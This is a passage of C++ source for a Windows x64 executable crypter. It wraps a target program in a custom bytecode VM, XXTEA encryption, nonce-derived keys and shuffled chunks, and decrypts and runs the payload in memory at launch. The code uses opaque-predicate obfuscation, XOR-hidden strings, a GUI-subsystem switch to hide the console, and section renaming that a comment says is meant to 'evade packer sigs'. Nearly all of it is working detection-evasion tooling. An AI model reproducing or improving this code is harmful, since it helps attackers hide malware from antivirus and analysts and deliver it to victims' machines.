                    NtCreateTh(&hA,THREAD_ALL_ACCESS,NULL,(HANDLE)-1,(PVOID)PxTR_ThreadA,&pxCtx,0,0,0,0,NULL);
                    NtCreateTh(&hB,THREAD_ALL_ACCESS,NULL,(HANDLE)-1,(PVOID)PxTR_ThreadB,&pxCtx,0,0,0,0,NULL);
                    if (hA && hB) {
                        NtWaitObj(hA,FALSE,NULL);
                        NtWaitObj(hB,FALSE,NULL);
                    }
                    if (hA) NtClose(hA);
                    if (hB) NtClose(hB);
                    NtClose(pxCtx.fenceEvent);
                }
            }
            // read chunks from file
            Bytes chunks[4];
            for (int ci = 0; ci < nChunks; ci++) {
                DWORD off = g_st.t->chunkOff[ci];
                DWORD sz  = g_st.t->chunkSz[ci];
                if (!sz) continue;
                if (off < (DWORD)(g_st.off + TAIL_SER_MAX) || off + sz > g_st.blob.size() - 0x14) return -2;
                chunks[ci].assign(g_st.blob.begin() + off, g_st.blob.begin() + off + sz);
            }
            // reassemble in logical order
            for (int logical = 0; logical < nChunks; logical++) {
                int phys = -1;
                for (int j = 0; j < nChunks; j++) {
                    if (g_st.t->chunkOrder[j] == logical) { phys = j; break; }
                }
                if (phys < 0) return -2;
                if (chunks[phys].empty()) continue;
                interleaved.insert(interleaved.end(), chunks[phys].begin(), chunks[phys].end());
            }
            if (opqFalse()) opqDead(interleaved.data(), 32);
            cf = 3;
        } break;
        case 2: {
            // legacy (pre-chunk) path -- not produced since FLAG_CHUNK is always set
            size_t overlayEnd = g_st.blob.size() - 0x14;
            for (size_t i = g_st.off + TAIL_SER_MAX; i < overlayEnd; i++) {
                interleaved.push_back(g_st.blob[i]);
            }
            cf = 3;
        } break;
        case 3: {
            // de interleave
            {
                Bytes deint;
                for (size_t i = 0, fi = 0; i < interleaved.size(); i++, fi++) {
                    deint.push_back(interleaved[i]);
                    if ((fi % 3) == 2 && i + 1 < interleaved.size()) i++;
                }
                interleaved = std::move(deint);
            }
            // verify sizes
            if (interleaved.size() != (size_t)g_st.t->vmCodeSz + (size_t)g_st.t->packSz) return -2;
            // store in g_st.blob so pointers remain valid
            // reserialize tail into blob prefix (serializeTail encrypts; undo with
            // the same keystream so parseTail sees plaintext)
            Bytes serTail = serializeTail(*g_st.t, 0); // seed=0
            tlvCrypt(serTail.data(), serTail.size(), 0);
            g_st.blob.resize(g_st.off + serTail.size());
            memcpy(&g_st.blob[g_st.off], serTail.data(), serTail.size());
            g_st.blob.insert(g_st.blob.end(), interleaved.begin(), interleaved.end());
            if (!parseTail(g_st.blob, g_st.off, _ts, g_st.off + serTail.size())) return -2;
            g_st.t = &_ts;
            g_st.vmCodePtr = g_st.blob.data() + g_st.off + serTail.size();
            // decrypt VM bytecode
            for (size_t vi = 0; vi < g_st.t->vmCodeSz; vi++) {
                g_st.vmCodePtr[vi] ^= (BYTE)(stubKey >> ((vi*3)&63));
            }
            g_st.payPtr = g_st.vmCodePtr + g_st.t->vmCodeSz;
            g_st.pay = Bytes(g_st.payPtr, g_st.payPtr + g_st.t->packSz);
            vmkStep(_vmk, 16); vmkFin(_vmk, g_st.k1, g_st.k2); // just in time
            return 3;
        }
        default: return -2;
        }
    }
}
static int s_vm() {
    volatile int cf = 0;
    while (1) {
        if (opqFalse()) opqDead(g_st.self, 32);
        switch (cf) {
        case 0: {
            noiseDecrypt();
            if (g_st.t->flags & 2) { cf = 1; } else { cf = 2; }
        } break;
        case 1: {
            xorOpmap((BYTE*)g_st.t->subtables, *g_st.t, g_st.vmCodePtr, g_st.payPtr);
            vmRun(g_st.pay.data(), g_st.pay.size(), g_st.vmCodePtr, g_st.t->vmCodeSz, (const BYTE*)g_st.t->subtables, g_st.t->dispOff, g_st.t->dispKey, g_st.k1, g_st.k2);
            if (opqTrue()) { cf = 2; } else { opqDead(g_st.pay.data(), 16); return -2; }
        } break;
        case 2: return 4;
        default: return -2;
        }
    }
}
static int s_dc() {
    volatile int cf = 0;
    while (1) {
        if (opqFalse()) opqDead(g_st.self, 16);
        switch (cf) {
        case 0: {
            noiseDecrypt();
            if (g_st.t->flags & 1) { cf = 1; } else { cf = 2; }
        } break;
        case 1: {
            g_st.pay = lzUnpack(g_st.pay);
            if (g_st.pay.empty()) return -2;
            cf = 2;
        } break;
        case 2: return 5;
        default: return -2;
        }
    }
}
static int s_ex() {
    volatile int cf = 0;
    while (1) {
        if (opqFalse()) opqDead(g_st.self, 8);
        switch (cf) {
        case 0: {
            noiseDecrypt();
            // verify payload hash
            { SHAX256 h; shax256i(&h); shax256u(&h, g_st.pay.data(), g_st.pay.size()); uint8_t fh[32]; shax256f(&h, fh);
              if (memcmp(fh, g_st.t->payHash, 8)) return -2; }
            cf = 1;
        } break;
        case 1: {
            if (opqTrue()) {
                return runInMem(g_st.pay, !!(g_st.t->flags & FLAG_VEH)) ? -1 : -2;
            }
            opqDead(g_st.pay.data(), 8);
            return -2;
        }
        default: return -2;
        }
    }
}

bool tryRun() {
    static StageFn stages[] = {
        s_chk, s_ld, s_prs, s_vm, s_dc, s_ex
    };
    int stage = 0;
    while (stage >= 0) {
        if (stage >= (int)(sizeof(stages)/sizeof(stages[0]))) return false;
        if (opqFalse()) opqDead((void*)stages, sizeof(stages)); // never
        stage = stages[stage]();
    }
    return stage == -1;
}

struct ResCtx { HANDLE dst; };
BOOL CALLBACK resCbk(HMODULE mod, LPCSTR type, LPSTR name, LONG_PTR ctx) {
    ResCtx* c = (ResCtx*)ctx;
    HRSRC res = FindResourceA(mod, name, type);
    if (!res) return TRUE;
    HGLOBAL glob = LoadResource(mod, res);
    UpdateResourceA(c->dst, type, name, MAKELANGID(LANG_NEUTRAL, SUBLANG_NEUTRAL), LockResource(glob), SizeofResource(mod, res));
    return TRUE;
}

BOOL CALLBACK resTypeCbk(HMODULE mod, LPSTR type, LONG_PTR ctx) {
    EnumResourceNamesA(mod, type, resCbk, ctx);
    return TRUE;
}

void cloneRes(const std::string& src, const std::string& dst) {
    // clone all resources
    HMODULE mod = LoadLibraryExA(src.c_str(), NULL, LOAD_LIBRARY_AS_DATAFILE);
    if (!mod) return;
    HANDLE h = BeginUpdateResourceA(dst.c_str(), FALSE);
    if (h) {
        ResCtx c = {h};
        EnumResourceTypesA(mod, resTypeCbk, (LONG_PTR)&c);
        EndUpdateResourceA(h, FALSE);
    }
    FreeLibrary(mod);
}

void scrambleSections(Bytes& data) {
    // evade packer sigs
    if (data.size() < sizeof(IMAGE_DOS_HEADER)) return;
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)data.data();
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return;
    IMAGE_NT_HEADERS64* nt = (IMAGE_NT_HEADERS64*)(data.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return;
    IMAGE_SECTION_HEADER* sect = IMAGE_FIRST_SECTION(nt);
    const char* names[] = {".text", ".data", ".rdata", ".bss", ".idata"};
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        memset(sect[i].Name, 0, 8);
        strncpy((char*)sect[i].Name, names[i % 5], 8);
    }
}

bool pack(const std::string& in, const std::string& out, bool vm, bool comp, bool veh, bool noconsole) {
    Bytes orig = loadFile(in);
    if (orig.size() < 2 || orig[0] != 'M' || orig[1] != 'Z') { printf(CLR_RED "error:" CLR_RST " '%s' is not a valid PE file\n", in.c_str()); return false; }
    printf(CLR_CYN "input:" CLR_RST " " CLR_GRN "%zu" CLR_RST " bytes\n", orig.size());
    // validate PE header bounds
    {
        DWORD peOff = *(DWORD*)(orig.data() + 0x3C);
        if (peOff + sizeof(IMAGE_NT_HEADERS64) > orig.size()) {
            printf(CLR_RED "error:" CLR_RST " corrupted PE header\n");
            return false;
        }
        auto* nth = (IMAGE_NT_HEADERS64*)(orig.data() + peOff);
        if (nth->Signature != IMAGE_NT_SIGNATURE) {
            printf(CLR_RED "error:" CLR_RST " invalid PE signature\n");
            return false;
        }
        if (nth->FileHeader.NumberOfSections == 0 || nth->FileHeader.NumberOfSections > 96) {
            printf(CLR_RED "error:" CLR_RST " bad section count\n");
            return false;
        }
    }
    // arch check
    if (orig.size() > 0x3C + 4) {
        DWORD peOff = *(DWORD*)(orig.data() + 0x3C);
        if (peOff + 6 <= orig.size()) {
            WORD machine = *(WORD*)(orig.data() + peOff + 4);
            if (machine == 0x014C) {
                printf(CLR_RED "error:" CLR_RST " 32-bit PE not supported\n");
                return false;
            }
            if (machine != 0x8664) {
                printf(CLR_RED "error:" CLR_RST " unsupported machine type 0x%04X\n", machine);
                return false;
            }
        }
    }

    BYTE flags = 0;
    Bytes pay = orig;

    if (comp) {
        flags |= 1;
        Bytes packed = lzPack(pay);
        printf(CLR_CYN "compressed:" CLR_RST " " CLR_GRN "%zu" CLR_RST " -> " CLR_GRN "%zu" CLR_RST " bytes (" CLR_GRN "%d%%" CLR_RST ")\n", pay.size(), packed.size(), (int)(100.0 * packed.size() / orig.size()));
        pay = packed;
    }

    // load stub early: keys derive from it + payload hash
    char self[MAX_PATH];
    GetModuleFileNameA(NULL, self, MAX_PATH);
    Bytes stub = loadFile(self);
    if (stub.empty()) { printf(CLR_RED "error:" CLR_RST " cannot read stub from self\n"); return false; }
    // v7.5: baseKey = fold over the stub's own .text (same for every pack).
    uint64_t baseKey = stubHash(stub);
    // v7.5 (#4): per-pack nonce, VM-encrypted inside the NvmHead region -- the
    // working stubKey = mixNonce(baseKey, nonce) can only be derived after the
    // stub's VM has run, so no key material is recoverable by a static fold.
    BYTE nonce[16];
    Bytes nvmRegion;
    {
        LARGE_INTEGER nqpc; QueryPerformanceCounter(&nqpc);
        std::mt19937_64 nRng(GetTickCount64() ^ (uint64_t)nqpc.QuadPart ^ (uint64_t)(uintptr_t)&nonce);
        for (int i = 0; i < 16; i++) nonce[i] = (BYTE)(nRng() & 0xFF);
        // prime vmRun once so g_vmOffPtr holds the live label offsets
        { BYTE d = 0; uint64_t z[NUM_OPS] = {}; vmRun(&d, 0, &d, 0, &d, z, 0, 0, 0); }
        // nonce VM: own opcode scatter, keys derived from baseKey only (the stub
        // must reconstruct them before any tail field is decrypted)
        BYTE opmapN[NUM_OPS] = {};
        BYTE subN[4][8];
        for (int tb = 0; tb < 4; tb++)
            for (int i = 0; i < 8; i++) subN[tb][i] = 0xFF;
        std::mt19937 rngN((uint32_t)nRng());
        struct SlotN { int t, i; };
        SlotN slotsN[32];
        int sn = 0;
        for (int tb = 0; tb < 4; tb++)
            for (int i = 0; i < 8; i++) slotsN[sn++] = {tb, i};
        std::shuffle(slotsN, slotsN + 32, rngN);
        for (int op = 0; op < NUM_OPS; op++) subN[slotsN[op].t][slotsN[op].i] = (BYTE)op;
        for (int tb = 0; tb < 4; tb++)
            for (int i = 0; i < 8; i++)
                if (subN[tb][i] < NUM_OPS) opmapN[subN[tb][i]] = (BYTE)((tb << 6) | i);
        uint64_t dispKeyN = nRng() | 1ull;
        uint64_t nvmDispOff[NUM_OPS];
        for (int j = 0; j < NUM_OPS; j++) nvmDispOff[j] = (uint64_t)g_vmOffPtr[j] ^ dispKeyN;
        VMK nk; uint8_t phN[8]; memcpy(phN, &baseKey, 8);
        vmkInit(nk, baseKey, phN); vmkStep(nk, 16);
        uint64_t nk1, nk2; vmkFin(nk, nk1, nk2);
        uint32_t canOffN[8] = {}; BYTE canExpN[8] = {};
        Bytes nonceCode = makeVmProgram(opmapN, (uint32_t)nRng(), canOffN, canExpN, 0);
        // pad to the fixed region size with encoded NOPs
        BYTE encNOP = opmapN[NOP_I];
        if (nonceCode.size() > NVM_CODE_SZ) {
            printf(CLR_RED "error:" CLR_RST " nonce VM program too large (%zu > %d)\n", nonceCode.size(), NVM_CODE_SZ);
            return false;
        }
        while (nonceCode.size() < NVM_CODE_SZ) nonceCode.push_back(encNOP);
        // encrypt a copy of the nonce; the plaintext stays in `nonce` for stubKey
        BYTE encNonce[16];
        memcpy(encNonce, nonce, 16);
        Bytes encNonceB(encNonce, encNonce + 16);
        vmEncryptPayload(encNonceB, nk1, nk2);
        // assemble + obfuscate the region (baseKey only)
        NvmHead nv = {};
        memcpy(nv.vmCode, nonceCode.data(), NVM_CODE_SZ);
        for (int i = 0; i < NVM_CODE_SZ; i++) nv.vmCode[i] ^= (BYTE)(baseKey >> ((i * 3) & 63));
        memcpy(nv.subtables, subN, sizeof(nv.subtables));
        for (int i = 0; i < (int)sizeof(nv.subtables); i++)
            ((BYTE*)nv.subtables)[i] ^= (BYTE)(baseKey >> ((i * 5) & 63));
        memcpy(nv.dispOff, nvmDispOff, sizeof(nv.dispOff));
        nv.dispKeyX = dispKeyN ^ baseKey;
        memcpy(nv.encNonce, encNonceB.data(), 16);
        nvmRegion.resize(sizeof(NvmHead));
        memcpy(nvmRegion.data(), &nv, sizeof(nv));
    }
    uint64_t stubKey = mixNonce(baseKey, nonce);
    uint8_t fh[32];
    { SHAX256 h; shax256i(&h); shax256u(&h, orig.data(), orig.size()); shax256f(&h, fh); }

    BYTE opmap_enc[NUM_OPS] = {};
    BYTE subtables[4][8];
    Bytes vmCode;
    uint32_t canOff[8] = {};
    BYTE     canExp[8] = {};
    BYTE     canCnt = 0;

    if (vm) {
        flags |= 2;
        std::mt19937 rng((uint32_t)GetTickCount() ^ (uint32_t)(uintptr_t)&rng);
        // fill subtables with sentinel
        for (int t = 0; t < 4; t++) {
            for (int i = 0; i < 8; i++) {
                subtables[t][i] = 0xFF;
            }
        }
        // scatter 27 ops across 32 slots
        struct Slot { int t, i; };
        Slot slots[32];
        int si = 0;
        for (int t = 0; t < 4; t++) {
            for (int i = 0; i < 8; i++) {
                slots[si++] = {t, i};
            }
        }
        std::shuffle(slots, slots + 32, rng);
        for (int op = 0; op < NUM_OPS; op++) {
            subtables[slots[op].t][slots[op].i] = (BYTE)op;
        }
        // build enc mapping: real op -> (table<<6)|index
        for (int t = 0; t < 4; t++) {
            for (int i = 0; i < 8; i++) {
                BYTE v = subtables[t][i];
                if (v < NUM_OPS) {
                    opmap_enc[v] = (t << 6) | i;
                }
            }
        }

        LARGE_INTEGER qpc; QueryPerformanceCounter(&qpc);
        std::mt19937_64 rng2(GetTickCount64() ^ (uint64_t)(uintptr_t)&rng2 ^ qpc.QuadPart);
        uint64_t key1, key2;
        VMK _vmk; vmkInit(_vmk, stubKey, fh); vmkStep(_vmk, 16); vmkFin(_vmk, key1, key2);

        // canary corridor
        {
            uint32_t nCan = 8;
            if (pay.size() < nCan * 2) nCan = (uint32_t)pay.size() > 0 ? 1 : 0;
            if (nCan > 0) {
                std::mt19937 crng((uint32_t)(key1 ^ (uint64_t)(uintptr_t)&pay));
                uint32_t skipHdr = pay.size() > 0x400 ? 0x400 : 0;
                uint32_t usable = (uint32_t)pay.size() - skipHdr;
                uint32_t step = usable / (nCan + 1);
                for (uint32_t c = 0; c < nCan; c++) {
                    uint32_t base = skipHdr + step * (c + 1);
                    uint32_t off = base + (crng() % (step > 0 ? step : 1));
                    if (off >= pay.size()) {
                        off = (uint32_t)pay.size() - 1;
                    }
                    canOff[c] = off;
                }
                std::shuffle(canOff, canOff + nCan, crng);
                BYTE prev = 0;
                for (uint32_t c = 0; c < nCan; c++) {
                    BYTE actual = pay[canOff[c]];
                    canExp[c] = actual ^ prev;
                    prev = actual;
                }
            }
            canCnt = (BYTE)nCan;
        }

        vmCode = makeVmProgram(opmap_enc, (uint32_t)rng2(), canOff, canExp, canCnt);
        vmEncryptPayload(pay, key1, key2);
        printf(CLR_CYN "vm encrypted:" CLR_RST " " CLR_GRN "%zu" CLR_RST " bytes of bytecode\n", vmCode.size());
    }

    if (veh) {
        flags |= FLAG_VEH;
    }

    // encrypt dispatch offsets
    uint64_t dispKey = 0;
    uint64_t encOff[NUM_OPS] = {};
    {
        std::mt19937_64 rng3(GetTickCount64() ^ (uint64_t)(uintptr_t)&stub);
        dispKey = rng3();
        // prime vmRun to populate g_vmOffPtr with live label offsets
        { BYTE d = 0; uint64_t z[28] = {}; vmRun(&d, 0, &d, 0, &d, z, 0, 0, 0); }
        if (g_vmOffPtr) {
            for (int j = 0; j < NUM_OPS; j++) {
                encOff[j] = (uint64_t)g_vmOffPtr[j] ^ dispKey;
            }
        }
    }

    if (!saveFile(out, stub)) return false;
    // cloneRes disabled: LoadLibraryExA intermittently locks output file
    Bytes result = loadFile(out);
    // v7.5 (#4): the VM-protected nonce region sits between the stub image and
    // the Tail; the stub locates it via the baseKey-masked tail offset.
    result.insert(result.end(), nvmRegion.begin(), nvmRegion.end());

    Tail t;
    memcpy(t.sig, _pd_sig, 8);
    t.origSz = (DWORD)orig.size();
    t.packSz = (DWORD)pay.size();
    t.flags = flags;
    t.vmCodeSz = (DWORD)vmCode.size();
    t.dispKey = dispKey;
    memcpy(t.dispOff, encOff, sizeof(encOff));
    memcpy(t.subtables, subtables, sizeof(subtables));
    t.canaryCnt = canCnt;
    memcpy(t.canaryOff, canOff, sizeof(canOff));
    memcpy(t.canaryExp, canExp, sizeof(canExp));
    // payload hash (truncated SHA-256 of original)
    memcpy(t.payHash, fh, 8);
    // hide signature with stubKey
    for (int si = 0; si < 8; si++) t.sig[si] ^= (BYTE)(stubKey >> (si*8));
    // obfuscate subtables
    xorOpmap((BYTE*)t.subtables, t, vmCode.empty() ? nullptr : vmCode.data(), pay.data());

    t.flags |= FLAG_CHUNK; // set before encrypt

    // encrypt Tail fields with stub derived key
    t.origSz ^= (DWORD)(stubKey & 0xFFFFFFFF);
    t.packSz ^= (DWORD)((stubKey >> 32) & 0xFFFFFFFF);
    t.flags  ^= (BYTE)((stubKey >> 16) & 0xFF);
    t.dispKey ^= stubKey;
    for (int si = 0; si < (int)sizeof(t.canaryOff); si++)
        ((BYTE*)t.canaryOff)[si] ^= (BYTE)(stubKey >> ((si*7)&63));
    for (int si = 0; si < (int)sizeof(t.canaryExp); si++)
        t.canaryExp[si] ^= (BYTE)(stubKey >> ((si*11)&63));
    t.canaryCnt ^= (BYTE)(stubKey & 0xFF);
    t.vmCodeSz ^= (DWORD)((stubKey >> 8) & 0xFFFFFFFF);
    for (int si = 0; si < 8; si++) t.payHash[si] ^= (BYTE)(stubKey >> ((si*13)&63));
    // encrypt VM bytecode
    for (size_t vi = 0; vi < vmCode.size(); vi++) {
        vmCode[vi] ^= (BYTE)(stubKey >> ((vi*3)&63));
    }
    DWORD tailOff = 0;

    // build overlay 
    {
        Bytes payload;
        if (!vmCode.empty()) {
            payload.insert(payload.end(), vmCode.begin(), vmCode.end());
        }
        payload.insert(payload.end(), pay.begin(), pay.end());

        // interleave payload
        Bytes interleaved;
        interleaved.reserve(payload.size() + payload.size() / 3 + 4);
        for (size_t i = 0; i < payload.size(); i++) {
            interleaved.push_back(payload[i]);
            if ((i % 3) == 2) {
                interleaved.push_back(0x00);
            }
        }

        t.chunkCnt = 4;
        size_t chunkBase = interleaved.size() / t.chunkCnt;
        size_t chunkRem  = interleaved.size() % t.chunkCnt;
        uint32_t rawOff[4] = {}, rawSz[4] = {};
        uint8_t  rawOrder[4] = {0, 1, 2, 3};

        std::mt19937 crng((uint32_t)(stubKey ^ result.size()));
        std::shuffle(rawOrder, rawOrder + 4, crng);

        // write Tail placeholder (TAIL_SER_MAX: real TLVs + possible decoys)
        tailOff = (DWORD)result.size();
        size_t tailPos = result.size();
        result.resize(result.size() + TAIL_SER_MAX);

        for (int ci = 0; ci < 4; ci++) {
            size_t gapSz = 128 + (crng() % 513);
            for (size_t j = 0; j < gapSz; j++) {
                result.push_back((BYTE)(crng() & 0xFF));
            }
            rawOff[ci] = (DWORD)result.size();
            uint8_t logical = rawOrder[ci];
            size_t start = logical * chunkBase + (logical < chunkRem ? logical : chunkRem);
            size_t end   = start + chunkBase + (logical < chunkRem ? 1 : 0);
            if (start >= interleaved.size()) { rawSz[ci] = 0; continue; }
            if (end > interleaved.size()) end = interleaved.size();
            rawSz[ci] = (DWORD)(end - start);
            result.insert(result.end(), interleaved.begin() + start, interleaved.begin() + end);
        }

        for (int ci = 0; ci < 4; ci++) { t.chunkOff[ci] = rawOff[ci]; t.chunkSz[ci] = rawSz[ci]; t.chunkOrder[ci] = rawOrder[ci]; }

        // generate split 128 bit key and XXTEA encrypt overlay chunks
        {
            std::mt19937_64 pxRng(GetTickCount64() ^ (uint64_t)(uintptr_t)&result ^ stubKey);
            DWORD pxKey[4] = {
                (DWORD)pxRng(), (DWORD)pxRng(),
                (DWORD)pxRng(), (DWORD)pxRng()
            };
            size_t overlayStart = tailPos + TAIL_SER_MAX;
            size_t overlayLen   = result.size() - overlayStart;
            size_t nWords = overlayLen / 4;
            if (nWords >= 2) {
                xxteaEncrypt((DWORD*)&result[overlayStart], (int)nWords, pxKey);
            }
            // XOR remainder (0-3 bytes)
            DWORD tailKey = pxKey[0] ^ pxKey[1] ^ pxKey[2] ^ pxKey[3];
            for (size_t i = nWords * 4; i < overlayLen; i++) {
                result[overlayStart + i] ^= (BYTE)(tailKey >> ((i & 3) * 8));
            }

            // v7.5: encode key words into the Tail with stubKey-derived masks.
            // (v7.4 patched them into a .pxkey guard block with fixed XOR constants.)
            for (int j = 0; j < 4; j++) {
                t.pxEnc[j] = pxKey[j] ^ pxKeyMask(stubKey, j);
            }
        }

        // encrypt chunk fields
        for (int si = 0; si < 4; si++) {
            t.chunkOff[si] ^= (DWORD)(stubKey >> ((si*11)&63));
        }
        for (int si = 0; si < 4; si++) {
            t.chunkSz[si]  ^= (DWORD)(stubKey >> ((si*17)&63));
        }
        for (int si = 0; si < 4; si++) {
            t.chunkOrder[si] ^= (BYTE)(stubKey >> ((si*13)&63));
        }
        t.chunkCnt ^= (BYTE)((stubKey >> 24) & 0xFF);

        // v7.5 (#2): TLV stream seed = stubKey ^ FINAL file size (final = current + tailOff 4 + trailing junk 16)
        Bytes serTail = serializeTail(t, (uint32_t)(stubKey ^ (uint64_t)(result.size() + 0x14)));
        memcpy(&result[tailPos], serTail.data(), serTail.size());
    }
    // encrypt the NVM region START with baseKey -- the stub locates the region,
    // recovers the nonce, and derives the tail position as nvmOff + NVM_REGION_SZ
    DWORD encTailOff = (DWORD)(tailOff - NVM_REGION_SZ) ^ (DWORD)(baseKey & 0xFFFFFFFF);
    result.push_back(encTailOff & 0xFF);
    result.push_back((encTailOff >> 8) & 0xFF);
    result.push_back((encTailOff >> 16) & 0xFF);
    result.push_back((encTailOff >> 24) & 0xFF);
    // v7.5 (#4): trailing 16 bytes are random junk -- the real nonce lives only in
    // the VM-protected NvmHead region
    {
        LARGE_INTEGER jqpc; QueryPerformanceCounter(&jqpc);
        std::mt19937_64 jRng(GetTickCount64() ^ (uint64_t)jqpc.QuadPart ^ (uint64_t)(uintptr_t)&jRng);
        for (int i = 0; i < 16; i++) result.push_back((BYTE)(jRng() & 0xFF));
    }

    if (noconsole) {
        IMAGE_DOS_HEADER* hdr = (IMAGE_DOS_HEADER*)result.data();
        IMAGE_NT_HEADERS64* nth = (IMAGE_NT_HEADERS64*)(result.data() + hdr->e_lfanew);
        nth->OptionalHeader.Subsystem = IMAGE_SUBSYSTEM_WINDOWS_GUI;
    }
    scrambleSections(result);

    if (!saveFile(out, result)) return false;
    printf(CLR_GRN "->" CLR_RST " %s (" CLR_GRN "%zu" CLR_RST " bytes)\n", out.c_str(), result.size());
    return true;
}

int main(int argc, char* argv[]) {
    DWORD mode = 0; GetConsoleMode(GetStdHandle(STD_OUTPUT_HANDLE), &mode);
    SetConsoleMode(GetStdHandle(STD_OUTPUT_HANDLE), mode | 0x0004);
    if (tryRun()) return 0;
    std::string in, out;
    bool vm = false, comp = false, veh = false, noconsole = false;
    for (int i = 1; i < argc; i++) {
        std::string a = argv[i];
        if (a == "--i" && i + 1 < argc) { in = argv[++i]; if (in.size() < 4 || _stricmp(in.c_str() + in.size() - 4, ".exe")) in += ".exe"; }
        else if (a == "--o" && i + 1 < argc) { out = argv[++i]; if (out.size() < 4 || _stricmp(out.c_str() + out.size() - 4, ".exe")) out += ".exe"; }
        else if (a == "--vm") vm = true;
        else if (a == "--c") comp = true;
        else if (a == "--veh") veh = true;
        else if (a == "--noconsole") noconsole = true;
    }
    if (in.empty()) {
        // help strings XOR'ed
        static const BYTE _eh[] = {0x09,0x37,0x31,0x19,0x2D,0x0D,0x02,0x00,0x45,0x10,0x50,0x46,0x5D,0x4A,0x46,0x4C,0x3D,0x2B,0x4F,0x00,0x10,0x11,0x18,0x11,0x07,0x59,0x14,0x0A,0x00,0x0A,0x0F,0x19,0x0F,0x74,0x0A,0xF3,0xE0,0xE5,0xE6,0xBE,0xA5,0xD2,0xEE,0xE6,0xF0,0xC6,0xE4,0xED,0xE9,0xA0,0xEA,0xE8,0xF4,0xB2,0xBE,0xB9,0xFC,0xB6,0xAB,0xFE,0xF0,0xF6,0xFE,0xA2,0xBD,0xC5,0xF0,0xD0,0xD5,0xCB,0xCC,0xCA,0xD6,0xFB,0xAD,0x88,0x89,0x87,0x86,0xC5,0x8D,0x92,0xC9,0xD9,0xDD,0xD7,0x8D,0x94,0x95,0x96,0x97,0xD1,0xD7,0xCA,0xCE,0xC8,0x9D,0xDB,0xC7,0xA5,0xE1,0xB6,0xAC,0xE4,0xB5,0xA7,0xA4,0xA3,0xC3,0xEA,0xEB,0xE1,0xE0,0xA1,0xEF,0xEC,0xB7,0xBB,0xBF,0xB1,0xEB,0xF6,0xF7,0xF8,0xF9,0xB5,0xAE,0xA8,0xAD,0xAB,0xAB,0xC0,0x91,0x83,0x97,0x8C,0xC5,0xCE,0x83,0x8D,0x8F,0x8B,0x9E,0x80,0x99,0xD4,0xCF,0x99,0x9F,0x82,0x86,0x80,0xAA,0x86,0x96,0x9B,0x92,0x9F,0x9F,0xD2,0x98,0x86,0x9A,0x29,0x0B,0x22,0x23,0x29,0x28,0x70,0x6A,0x28,0x29,0x2A,0x2B,0x2C,0x2D,0x2E,0x2F,0x30,0x31,0x44,0x5E,0x34,0x70,0x78,0x74,0x6A,0x60,0x6A,0x6F,0x75,0x72,0x70,0x15,0x00,0x01,0x0F,0x0E,0x47,0x05,0x06,0x07,0x08,0x09,0x0A,0x0B,0x0C,0x0D,0x0E,0x0F,0x7C,0x6B,0x05,0x04,0x14,0x56,0x59,0x5A,0x48,0x4B,0x5F,0x48,0x4F,0x54,0x51,0x51,0x4A,0x61,0x62,0x6E,0x69,0x33,0x23,0x2F,0x68,0x69,0x6A,0x6B,0x6C,0x6D,0x6E,0x6F,0x70,0x07,0x17,0x1B,0x74,0x25,0x37,0x30,0x3D,0x74,0x3C,0x3A,0x29,0x31,0x2A,0x7F,0x04,0x04,0x01,0x11,0x1D,0x15,0x12,0x0E,0x07,0x07,0x60,0x4B,0x4C,0x40,0x43,0x01,0x1F,0x12,0x1D,0x1D,0x07,0x1A,0x1A,0x12,0x58,0x59,0x5A,0x3C,0x29,0x34,0x5E,0x0C,0xF5,0xE3,0xF1,0xFA,0xF7,0xF1,0xE3,0xEA,0xA8,0xA1,0xE4,0xE4,0xAC,0xEE,0xE1,0xE1,0xE3,0xFE,0xFE,0xF6,0xB4,0xE2,0xFF,0xF9,0xFC,0xF6,0xED,0xB2};
        char buf[512]; uint8_t k = 0x5D;
        for (int i = 0; i < (int)sizeof(_eh); i++) {
            buf[i] = _eh[i] ^ (uint8_t)(k + i);
        }
        buf[sizeof(_eh)] = 0;
        printf(CLR_CYN "%s" CLR_RST "\n", buf);
        return 1;
    }
    if (out.empty()) {
        auto d = in.rfind('.');
        out = d != std::string::npos ? in.substr(0, d) + "_packed" + in.substr(d) : in + "_packed.exe";
    }
    if (!vm && !comp && !veh && !noconsole) {
        static const BYTE _en[] = {
            0x48,0x21,0x33,0x2C,0x2A,0x2A,0x22,0x7C,0x67,0x26,0x26,0x6A,0x2D,0x20,0x2C,0x29,
            0x3C,0x70,0x22,0x22,0x36,0x37,0x3C,0x30,0x3E,0x3D,0x3D,0x57,0x51
        };
        char b2[32]; uint8_t k2 = 0x3F;
        for (int i = 0; i < (int)sizeof(_en); i++) {
            b2[i] = _en[i] ^ (uint8_t)(k2 + i);
        }
        b2[sizeof(_en)] = 0;
        printf(CLR_YEL "%s" CLR_RST "\n", b2);
        return 1;
    }
    return pack(in, out, vm, comp, veh, noconsole) ? 0 : 1;
}
